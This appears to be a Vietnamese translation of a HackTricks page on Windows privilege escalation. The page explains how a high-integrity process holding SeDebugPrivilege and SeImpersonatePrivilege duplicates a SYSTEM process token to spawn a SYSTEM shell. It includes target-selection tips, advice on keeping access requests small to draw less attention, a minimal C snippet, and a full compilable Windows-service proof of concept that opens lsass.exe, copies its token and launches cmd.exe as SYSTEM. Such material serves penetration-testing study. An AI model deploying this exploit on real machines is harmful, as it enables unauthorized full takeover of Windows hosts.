# <span class="translation-source-anchor" id="sedebug--seimpersonate---copy-token"></span>SeDebug + SeImpersonate - Sao chép Token

{{#include ../../banners/hacktricks-training.md}}

Trang này trình bày biến thể **đánh cắp token thủ công** , trong đó một ngữ cảnh **Toàn vẹn cao** đã có **`SeDebugPrivilege`** và **`SeImpersonatePrivilege`** mở một tiến trình **SYSTEM** phù hợp, **sao chép token của tiến trình đó** rồi **tạo một tiến trình mới** bằng token đó.

Nếu bạn chỉ cần một shell `SYSTEM` nhanh chóng từ tiến trình quản trị viên có đặc quyền, hãy xem thêm:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

Nếu bạn **không** có đường truy cập handle tiến trình nhưng lại có **`SeImpersonatePrivilege`**, phương pháp **named pipe / Potato** thường dễ hơn:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Phân loại nhanh

Trước khi thử phương pháp sao chép token, hãy xác nhận tiến trình hiện tại đã ở trong một ngữ cảnh hữu ích:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege"
```

Notes:

- **`SeDebugPrivilege`** cho phép bạn mở nhiều tiến trình SYSTEM **không được bảo vệ** ngay cả khi DACL của chúng thường sẽ chặn bạn.
- **`SeImpersonatePrivilege`** giúp **`CreateProcessWithTokenW`** khả thi sau đó.
- Nếu phương pháp sao chép token chỉ cấp cho bạn một token SYSTEM yếu hoặc bị lọc, hãy đánh cắp token từ một **tiến trình SYSTEM khác**.

## <span class="translation-source-anchor" id="pick-the-target-process-carefully"></span>Chọn tiến trình mục tiêu cẩn thận

Kỹ thuật này thường được minh họa với **`lsass.exe`**, nhưng trên Windows hiện đại, đó thường là **mục tiêu không phù hợp**:

- Nếu bật **LSA Protection / RunAsPPL** , **`lsass.exe`** sẽ được bảo vệ và một tiến trình quản trị viên thông thường dù có `SeDebugPrivilege` vẫn không thể mở nó.<sup>[[2]](#references)</sup>
- Ưu tiên các **tiến trình SYSTEM không phải PPL** như **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** hoặc một phiên bản **`svchost.exe`** khởi chạy sớm.
- **Các tiến trình được bảo vệ** và một số tiến trình đặc biệt như **`System`** hoặc **`csrss.exe`** không phải là mục tiêu thực tế từ user-mode cho kỹ thuật này.
- Dùng **Process Hacker / Process Explorer** chạy với quyền nâng cao để xác minh token mục tiêu thực sự có các đặc quyền bạn cần trước khi sao chép.

## <span class="translation-source-anchor" id="api-details-that-matter-in-practice"></span>Chi tiết API quan trọng trong thực tế

Nhiều PoC công khai yêu cầu **`PROCESS_ALL_ACCESS`** và **`TOKEN_ALL_ACCESS`**, nhưng cách đó gây nhiều chú ý hơn mức cần thiết. Trên thực tế:

- Mở tiến trình mục tiêu chỉ với các quyền cần thiết (thường là **`PROCESS_QUERY_INFORMATION`** hoặc **`PROCESS_QUERY_LIMITED_INFORMATION`**).
- Mở token với các quyền cần thiết để tạo tiến trình: **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.
- Dùng **`DuplicateTokenEx(..., TokenPrimary, ...)`** để tạo **token chính**; chỉ có token mạo danh thì không đủ để tạo tiến trình mới.
- Nếu **`CreateProcessWithTokenW`** thất bại với lỗi **`1314`**, hãy chuyển sang **`CreateProcessAsUserW`**.
- Nếu khởi chạy từ **dịch vụ / Session 0**, hãy nhớ rằng **`CreateProcessWithTokenW`** giữ tiến trình con trong **phiên của tiến trình gọi**. Nếu cần một shell desktop hiển thị được, hãy dùng **`CreateProcessAsUserW`** và chuyển token sang phiên mong muốn.<sup>[[1]](#references)</sup>

Quy trình tối giản theo hướng hiện đại sẽ như sau:

```c
HANDLE hp = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
HANDLE hTok = NULL, hDup = NULL;
OpenProcessToken(hp, TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY, &hTok);
DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, NULL,
                 SecurityImpersonation, TokenPrimary, &hDup);
CreateProcessWithTokenW(hDup, LOGON_WITH_PROFILE,
                        L"C:\\Windows\\System32\\cmd.exe",
                        NULL, 0, NULL, NULL, &si, &pi);
```

## <span class="translation-source-anchor" id="full-service-poc"></span>PoC dịch vụ đầy đủ

Đoạn mã sau **khai thác các đặc quyền `SeDebugPrivilege` và `SeImpersonatePrivilege`** để sao chép token từ một **tiến trình chạy với quyền SYSTEM** và có **toàn bộ đặc quyền của token**. Trong trường hợp này, có thể biên dịch đoạn mã và dùng làm **tệp nhị phân dịch vụ Windows** để xác minh primitive này hoạt động.<sup>[[3]](#references)</sup>

Phần chính của **đoạn mã thực hiện nâng quyền** nằm trong hàm **`Exploit`** . Bên trong hàm đó, bạn có thể thấy **`lsass.exe`** được tìm kiếm, **token của nó được sao chép**, rồi token đó được dùng để khởi chạy một **`cmd.exe`** mới với toàn bộ đặc quyền của token đã sao chép.

Trên các máy chủ hiện đại, bạn thường sẽ muốn thay **`lsass.exe`** bằng một **tiến trình SYSTEM không phải PPL** khác, chẳng hạn như **`winlogon.exe`**, **`wininit.exe`** hoặc **`services.exe`**.

Các tiến trình khác chạy với quyền SYSTEM và có toàn bộ hoặc phần lớn đặc quyền của token gồm: **`services.exe`**, **`svchost.exe`** (một số tiến trình đầu tiên), **`wininit.exe`**, **`csrss.exe`**... Hãy nhớ rằng nhìn chung, bạn **sẽ không thể sao chép token từ một tiến trình được bảo vệ**.

```c
// From https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html
#include <windows.h>
#include <tlhelp32.h>
#include <tchar.h>
#pragma comment (lib, "advapi32")

TCHAR* serviceName = TEXT("TokenDanceSrv");
SERVICE_STATUS serviceStatus;
SERVICE_STATUS_HANDLE serviceStatusHandle = 0;
HANDLE stopServiceEvent = 0;

//This function will find the pid of a process by name
int FindTarget(const char *procname) {

	HANDLE hProcSnap;
	PROCESSENTRY32 pe32;
	int pid = 0;

	hProcSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (INVALID_HANDLE_VALUE == hProcSnap) return 0;

	pe32.dwSize = sizeof(PROCESSENTRY32);

	if (!Process32First(hProcSnap, &pe32)) {
			CloseHandle(hProcSnap);
			return 0;
	}

	while (Process32Next(hProcSnap, &pe32)) {
			if (lstrcmpiA(procname, pe32.szExeFile) == 0) {
					pid = pe32.th32ProcessID;
					break;
			}
		}

	CloseHandle(hProcSnap);

	return pid;
}


int Exploit(void) {

    HANDLE hSystemToken, hSystemProcess;
	HANDLE dupSystemToken = NULL;
    HANDLE hProcess, hThread;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
	int pid = 0;


    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));

	// open high privileged process
	if ( pid = FindTarget("lsass.exe") )
		hSystemProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
	else
		return -1;

	// extract high privileged token
    if (!OpenProcessToken(hSystemProcess, TOKEN_ALL_ACCESS, &hSystemToken)) {
        CloseHandle(hSystemProcess);
        return -1;
    }

	// make a copy of a token
	DuplicateTokenEx(hSystemToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupSystemToken);

	// and spawn a new process with higher privs
    CreateProcessAsUserA(dupSystemToken, "C:\\windows\\system32\\cmd.exe",
						NULL, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);

    return 0;
}


void WINAPI ServiceControlHandler( DWORD controlCode ) {
	switch ( controlCode ) {
		case SERVICE_CONTROL_SHUTDOWN:
		case SERVICE_CONTROL_STOP:
			serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
			SetServiceStatus( serviceStatusHandle, &serviceStatus );

			SetEvent( stopServiceEvent );
			return;

		case SERVICE_CONTROL_PAUSE:
			break;

		case SERVICE_CONTROL_CONTINUE:
			break;

		case SERVICE_CONTROL_INTERROGATE:
			break;

		default:
			break;
	}
	SetServiceStatus( serviceStatusHandle, &serviceStatus );
}

void WINAPI ServiceMain( DWORD argc, TCHAR* argv[] ) {
	// initialise service status
	serviceStatus.dwServiceType = SERVICE_WIN32;
	serviceStatus.dwCurrentState = SERVICE_STOPPED;
	serviceStatus.dwControlsAccepted = 0;
	serviceStatus.dwWin32ExitCode = NO_ERROR;
	serviceStatus.dwServiceSpecificExitCode = NO_ERROR;
	serviceStatus.dwCheckPoint = 0;
	serviceStatus.dwWaitHint = 0;

	serviceStatusHandle = RegisterServiceCtrlHandler( serviceName, ServiceControlHandler );

	if ( serviceStatusHandle ) {
		// service is starting
		serviceStatus.dwCurrentState = SERVICE_START_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do initialisation here
		stopServiceEvent = CreateEvent( 0, FALSE, FALSE, 0 );

		// running
		serviceStatus.dwControlsAccepted |= (SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_RUNNING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		Exploit();
		WaitForSingleObject( stopServiceEvent, -1 );

		// service was stopped
		serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do cleanup here
		CloseHandle( stopServiceEvent );
		stopServiceEvent = 0;

		// service is now stopped
		serviceStatus.dwControlsAccepted &= ~(SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_STOPPED;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );
	}
}


void InstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CREATE_SERVICE );

	if ( serviceControlManager ) {
		TCHAR path[ _MAX_PATH + 1 ];
		if ( GetModuleFileName( 0, path, sizeof(path)/sizeof(path[0]) ) > 0 ) {
			SC_HANDLE service = CreateService( serviceControlManager,
							serviceName, serviceName,
							SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
							SERVICE_AUTO_START, SERVICE_ERROR_IGNORE, path,
							0, 0, 0, 0, 0 );
			if ( service )
				CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

void UninstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CONNECT );

	if ( serviceControlManager ) {
		SC_HANDLE service = OpenService( serviceControlManager,
			serviceName, SERVICE_QUERY_STATUS | DELETE );
		if ( service ) {
			SERVICE_STATUS serviceStatus;
			if ( QueryServiceStatus( service, &serviceStatus ) ) {
				if ( serviceStatus.dwCurrentState == SERVICE_STOPPED )
					DeleteService( service );
			}
			CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

int _tmain( int argc, TCHAR* argv[] )
{
	if ( argc > 1 && lstrcmpi( argv[1], TEXT("install") ) == 0 ) {
		InstallService();
	}
	else if ( argc > 1 && lstrcmpi( argv[1], TEXT("uninstall") ) == 0 ) {
		UninstallService();
	}
	else  {
		SERVICE_TABLE_ENTRY serviceTable[] = {
			{ serviceName, ServiceMain },
			{ 0, 0 }
		};

		StartServiceCtrlDispatcher( serviceTable );
	}

	return 0;
}
```

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Hàm CreateProcessWithTokenW (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [Cấu hình tính năng bảo vệ LSA bổ sung (Microsoft Learn)](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)
- [3] [Chạy chương trình của tôi dưới dạng dịch vụ (cboard.cprogramming.com) – bộ khung dịch vụ Windows được PoC sử dụng](https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html)

{{#include ../../banners/hacktricks-training.md}}
